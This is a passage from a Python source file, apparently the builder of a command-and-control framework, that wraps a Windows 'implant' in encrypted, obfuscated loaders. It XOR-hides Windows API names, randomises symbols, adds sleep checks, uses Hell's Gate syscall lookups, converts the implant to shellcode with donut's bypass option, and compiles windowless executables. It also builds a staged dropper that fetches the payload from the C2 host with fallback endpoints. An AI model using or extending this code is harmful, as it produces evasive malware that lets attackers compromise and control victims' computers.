            "inv_scatter":   xor_zig(bytes(inv256)),
        },
        "enc_str_lens": {
            "nt_alloc_vm":   len(b"NtAllocateVirtualMemory\x00"),
            "nt_protect_vm": len(b"NtProtectVirtualMemory\x00"),
            "flush_icache":  len(b"FlushInstructionCache\x00"),
            "rtl_add_ft":    len(b"RtlAddFunctionTable\x00"),
            "kernel32_dll":  len(b"kernel32.dll\x00"),
            "ntdll_dll":     len(b"ntdll.dll\x00"),
            "inv_scatter":   256,
        },
        "sym": sym,
    }


def _build_hg_ctx(ct: bytes, key: bytes, nonce: bytes, config: dict) -> dict:
    """Build Hell's Gate template context: extends basic ctx with custom export walker + SSN symbols."""
    ctx = _build_c_ctx(ct, key, nonce, config)
    ctx["sym"].update({
        "fn_cmpstr":     _rand_id("cs_"),
        "fn_get_proc":   _rand_id("gp_"),
        "fn_get_ssn":    _rand_id("gs_"),
        "var_stub_tmpl": _rand_id("st_"),
        "var_stub_mem":  _rand_id("sm_"),
    })
    return ctx


def _build_go_ctx(ct: bytes, key: bytes, nonce: bytes, config: dict) -> dict:
    """Build template context for the Go shellcode runner."""
    obf = config.get("obfuscation", {}) or {}
    crypter_opts = obf.get("pe_crypter_opts", {}) or {}

    str_xor_key = secrets.token_bytes(16)

    def xor_go(s: bytes) -> str:
        out = bytes(b ^ str_xor_key[i % 16] for i, b in enumerate(s))
        return _format_go_array(out)

    scatter_data, _perm16, inv256 = _nibble_scatter(ct)
    n_chunks = random.randint(3, 6)
    raw_chunks = _chunk_ciphertext(scatter_data, n_chunks)

    payload_chunks_go = [
        {
            "data_go": _format_go_array(c["data"]),
            "key_go":  ", ".join(f"0x{b:02x}" for b in c["key"]),
            "len_raw": c["len"],
        }
        for c in raw_chunks
    ]

    sigma_xored, sigma_key  = _mask_sigma()
    key_xored,   key_mask   = _mask_bytes(key)
    nonce_xored, nonce_mask = _mask_bytes(nonce)

    sym = {
        "xk":       _rand_id("xk_"),
        "xdec":     _rand_id("xd_"),
        "qr":       _rand_id("qr_"),
        "ccblk":    _rand_id("cb_"),
        "cc20":     _rand_id("cc_"),
        "sdec":     _rand_id("sd_"),
        "asm":      _rand_id("as_"),
        "getkeys":  _rand_id("gk_"),
        "einv":     _rand_id("iv_"),
        "cpfx":     _rand_id("d_"),
        "ckpfx":    _rand_id("dk_"),
        "vck":      _rand_id("ck_"),
        "vkm":      _rand_id("km_"),
        "vcn":      _rand_id("cn_"),
        "vnm":      _rand_id("nm_"),
        "es_ntdll": _rand_id("end_"),
        "es_k32":   _rand_id("ek_"),
        "es_navm":  _rand_id("na_"),
        "es_nvpm":  _rand_id("nv_"),
        "es_ncth":  _rand_id("nc_"),
        "es_wfso":  _rand_id("wf_"),
        "es_gsi":   _rand_id("gs_"),
        "es_gv":    _rand_id("gv_"),
        "es_rok":   _rand_id("rk_"),
        "es_ad32":  _rand_id("ea_"),
        "sx":       _rand_id("sx_"),
        "sk2":      _rand_id("sk_"),
    }

    # SYSTEM_INFO is 9 DWORDs on x64 (36 bytes) — use 5 uint64s to be safe
    si_struct_qwords = 5

    return {
        "str_xor_key_go":        _format_go_array(str_xor_key),
        "sigma_xored":           sigma_xored,
        "sigma_key":             sigma_key,
        "chacha_key_xored_go":   _format_go_array(key_xored),
        "key_mask_go":           _format_go_array(key_mask),
        "chacha_nonce_xored_go": _format_go_array(nonce_xored),
        "nonce_mask_go":         _format_go_array(nonce_mask),
        "payload_chunks_go":     payload_chunks_go,
        "total_ct_len":          len(ct),
        "total_ne_len":          len(scatter_data),
        "loader_sleep_ms":       int(crypter_opts.get("sleep_ms", 0)) or random.randint(2000, 4000),
        "crypter_sleep_check":   bool(crypter_opts.get("sleep_check", True)),
        "si_struct_qwords":      si_struct_qwords,
        "enc_strings_go": {
            "inv_scatter":        xor_go(bytes(inv256)),
            "ntdll":              xor_go(b"ntdll.dll"),
            "kernel32":           xor_go(b"kernel32.dll"),
            "nt_alloc_vm":        xor_go(b"NtAllocateVirtualMemory"),
            "nt_protect_vm":      xor_go(b"NtProtectVirtualMemory"),
            "nt_create_thread":   xor_go(b"NtCreateThreadEx"),
            "wait_for_single":    xor_go(b"WaitForSingleObject"),
            "get_system_info":    xor_go(b"GetSystemInfo"),
            "get_version":        xor_go(b"GetVersion"),
            "reg_open_key":       xor_go(b"RegOpenKeyExA"),
            "advapi32":           xor_go(b"advapi32.dll"),
        },
        "sym": sym,
    }


def _compile_go_loader(loader_src: Path, out_path: Path, build_dir: Path) -> bool:
    go_build_dir = build_dir / "go_build"
    go_build_dir.mkdir(exist_ok=True)
    shutil.copy2(loader_src, go_build_dir / "main.go")
    (go_build_dir / "go.mod").write_text("module loader\n\ngo 1.21\n")

    env = os.environ.copy()
    env["GOOS"] = "windows"
    env["GOARCH"] = "amd64"
    env["CGO_ENABLED"] = "0"
    env["GOFLAGS"] = ""

    cmd = [
        "go", "build",
        "-trimpath",
        "-ldflags", "-s -w -H windowsgui",
        "-o", str(out_path),
        ".",
    ]
    result = subprocess.run(cmd, capture_output=True, text=True, timeout=120,
                            env=env, cwd=str(go_build_dir))
    if result.returncode != 0:
        (build_dir / "crypter_go_error.log").write_text(
            f"Command: {' '.join(cmd)}\n\nSTDOUT:\n{result.stdout}\n\nSTDERR:\n{result.stderr}")
        return False
    return out_path.exists()


def _wrap_with_crypter(binary_path: Path, build_dir: Path, config: dict) -> Path | None:
    target_os = config.get("target", {}).get("os", "windows")
    if target_os != "windows":
        return None

    obf = config.get("obfuscation", {}) or {}
    crypter_opts = obf.get("pe_crypter_opts", {}) or {}
    loader_type = crypter_opts.get("loader_type", "basic")

    pe_data = binary_path.read_bytes()
    ct, key, nonce = _chacha20_encrypt(pe_data)

    name = config.get("name", "implant")
    crypter_dir = build_dir / "crypter"
    crypter_dir.mkdir(exist_ok=True)
    out_path = crypter_dir / f"{name}.exe"

    target_arch = config.get("target", {}).get("arch", "x64")

    if loader_type == "go" and target_arch == "x64":
        if not _check_go_gc():
            return None
        try:
            import donut as _donut
            sc_data = _donut.create(file=str(binary_path), arch=2, bypass=1)
        except Exception:
            sc_data = None
        if not sc_data:
            return None
        ct, key, nonce = _chacha20_encrypt(bytes(sc_data))
        ctx = _build_go_ctx(ct, key, nonce, config)
        tmpl = jinja_env.get_template("crypter_loader_go.go.j2")
        loader_src = crypter_dir / "loader_go.go"
        loader_src.write_text(tmpl.render(**ctx))
        compiled = _compile_go_loader(loader_src, out_path, crypter_dir)
        if not compiled:
            return None
    elif loader_type == "zig" and target_arch == "x64":
        ctx = _build_zig_ctx(ct, key, nonce, config)
        tmpl = jinja_env.get_template("crypter_loader_zig.zig.j2")
        loader_src = crypter_dir / "loader_zig.zig"
        loader_src.write_text(tmpl.render(**ctx))
        compiled = _check_zig() and _compile_zig_loader(loader_src, out_path, crypter_dir)
        if not compiled:
            return None
    elif loader_type == "hellsgate":
        ctx = _build_hg_ctx(ct, key, nonce, config)
        tmpl = jinja_env.get_template("crypter_loader_hellsgate.c.j2")
        loader_src = crypter_dir / "loader_hg.c"
        loader_src.write_text(tmpl.render(**ctx))
        compiled = False
        if _check_zig():
            compiled = _compile_c_with_zig(loader_src, out_path, crypter_dir, config)
        if not compiled:
            compiled = _compile_c_fallback(loader_src, out_path, crypter_dir, config)
        if not compiled:
            return None
    else:
        ctx = _build_c_ctx(ct, key, nonce, config)
        tmpl = jinja_env.get_template("crypter_loader.c.j2")
        loader_src = crypter_dir / "loader.c"
        loader_src.write_text(tmpl.render(**ctx))
        compiled = False
        if _check_zig():
            compiled = _compile_c_with_zig(loader_src, out_path, crypter_dir, config)
        if not compiled:
            compiled = _compile_c_fallback(loader_src, out_path, crypter_dir, config)
        if not compiled:
            return None

    _postprocess_pe(out_path)
    return out_path


def _staged_endpoints(config: dict, c2_host: str, c2_port: int, token: str) -> list[dict]:
    """Endpoint list the dropper walks through, in order.

    1. the C2 that built the implant, 2. the same host on the other scheme,
    3. an optional alternate host from the build options.
    """
    obf = config.get("obfuscation", {}) or {}
    crypter_opts = obf.get("pe_crypter_opts", {}) or {}
    path = f"/st/{token}"

    primary_secure = c2_port in (443, 8443)
    eps = [{"host": c2_host, "path": path, "port": c2_port, "secure": primary_secure}]

    if bool(crypter_opts.get("stager_fallback", True)):
        alt_port = 8443 if primary_secure else 8080
        if alt_port != c2_port:
            eps.append({"host": c2_host, "path": path, "port": alt_port,
                        "secure": not primary_secure})

    alt = str(crypter_opts.get("stager_alt_url", "") or "").strip()
    if alt:
        from urllib.parse import urlparse
        u = urlparse(alt if "//" in alt else f"//{alt}", scheme="https")
        if u.hostname:
            eps.append({
                "host": u.hostname,
                "path": u.path.rstrip("/") + path if u.path and u.path != "/" else path,
                "port": u.port or (443 if u.scheme == "https" else 80),
                "secure": u.scheme == "https",
            })
    return eps[:3]


def _wrap_with_staged_crypter(binary_path: Path, build_dir: Path, config: dict,
                               c2_host: str, c2_port: int):
    """
    Build a staged dropper: small PE that downloads the payload from C2 at runtime.

    Returns (dropper_path, token, header, ciphertext, key) or
    (None, "", b"", b"", b"") on failure. The header carries the nonce and the
    Poly1305 tag, so the server needs no secret state to serve the stage.
    """
    from ..stage_proto import seal

    target_os = config.get("target", {}).get("os", "windows")
    if target_os != "windows":
        return None, "", b"", b"", b""

    target_arch = config.get("target", {}).get("arch", "x64")
    donut_arch = 2 if target_arch == "x64" else 1
    try:
        import donut as _donut
        sc_data = _donut.create(file=str(binary_path), arch=donut_arch, bypass=1)
    except Exception:
        sc_data = None
    if not sc_data:
        return None, "", b"", b"", b""

    key = secrets.token_bytes(32)
    nonce = secrets.token_bytes(12)
    token = secrets.token_urlsafe(16)
    header, ct = seal(bytes(sc_data), key, nonce)

    name = config.get("name", "implant")
    crypter_dir = build_dir / "crypter_staged"
    crypter_dir.mkdir(exist_ok=True)
    out_path = crypter_dir / f"{name}_staged.exe"

    ctx = _build_staged_c_ctx(key, config, _staged_endpoints(config, c2_host, c2_port, token))
    tmpl = jinja_env.get_template("crypter_loader_staged.c.j2")
    loader_src = crypter_dir / "loader_staged.c"
    loader_src.write_text(tmpl.render(**ctx))

    extra = ["-lwinhttp"]
    compiled = False
    if _check_zig():
        compiled = _compile_c_with_zig(loader_src, out_path, crypter_dir, config, extra)
    if not compiled:
        compiled = _compile_c_fallback(loader_src, out_path, crypter_dir, config, extra)

    if not compiled:
        return None, "", b"", b"", b""

    _postprocess_pe(out_path)
    return out_path, token, header, ct, key
